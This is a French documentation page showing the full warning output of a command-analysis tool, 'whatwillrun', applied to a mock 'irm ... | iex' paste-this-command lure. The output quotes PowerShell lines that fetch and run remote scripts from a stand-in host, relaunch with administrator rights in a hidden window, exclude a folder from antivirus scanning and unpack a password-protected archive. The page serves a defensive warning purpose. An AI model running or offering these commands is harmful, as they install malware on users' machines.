# La réponse entière

Ce que `whatwillrun` dit de la commande de l'animation. C'est une copie inoffensive d'une vraie campagne : le site n'existe pas et les programmes sont quelques zéros.

```console
$ whatwillrun "irm https://setup.example/ps | iex"
STOP. Ne lancez pas ça.

Ce qui va s'exécuter
   1. votre commande
   2.   ps (script PowerShell)                       824 o
        https://setup.example/ps
   3.     script PowerShell caché à l'intérieur      185 o
   4.       update.ps1 (script PowerShell)           en administrateur, dans une fenêtre cachée, 848 o
            https://setup.example/encrypted/update.ps1
   5.         script PowerShell caché à l'intérieur  522 o
   6.           7za.exe (programme)                  102 o, inconnu de VirusTotal
                https://setup.example/encrypted/7za.exe
   7.           1.exe (programme)                    214 o, inconnu de VirusTotal, dans 1.zip
                https://setup.example/encrypted/1.zip

Pourquoi
  - contient du code chiffré, avec sa clé, qui est déchiffré puis lancé (étape 2, ligne 1)
      Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', 'irm -Uri "https://setup.example/encrypted/update.ps1" -UserAg…
  - demande à l'antivirus d'ignorer un dossier, puis lance un programme depuis ce dossier (étape 5, ligne 8)
      C:\Users\user\AppData\Local\Temp\svc_<?>\7za.exe
  - se lance dans une fenêtre cachée (étape 3, ligne 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex
  - ouvre une archive dont le mot de passe est dans le script, ce qui aveugle l'antivirus (étape 5, ligne 8)
      https://setup.example/encrypted/1.zip (1)

Bon à savoir
  - demande les droits d'administrateur (étape 3, ligne 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex

D'où ça vient
  - setup.example

Pas vérifié
  - 6. 7za.exe : je ne l'ai ni ouvert ni lancé, et rien ne garantit ce qu'il contient : https://www.virustotal.com/gui/file/49b33cab77937532fd45e7ad1f43b30522bd249b12bd7206c0f6377416ba4dbe
  - 7. 1.exe : l'archive est protégée, ou d'un genre que je n'ouvre pas

À faire
  Fermez la page qui vous a donné ça. Déjà lancé ? Tapez : whatwillrun --infected
```
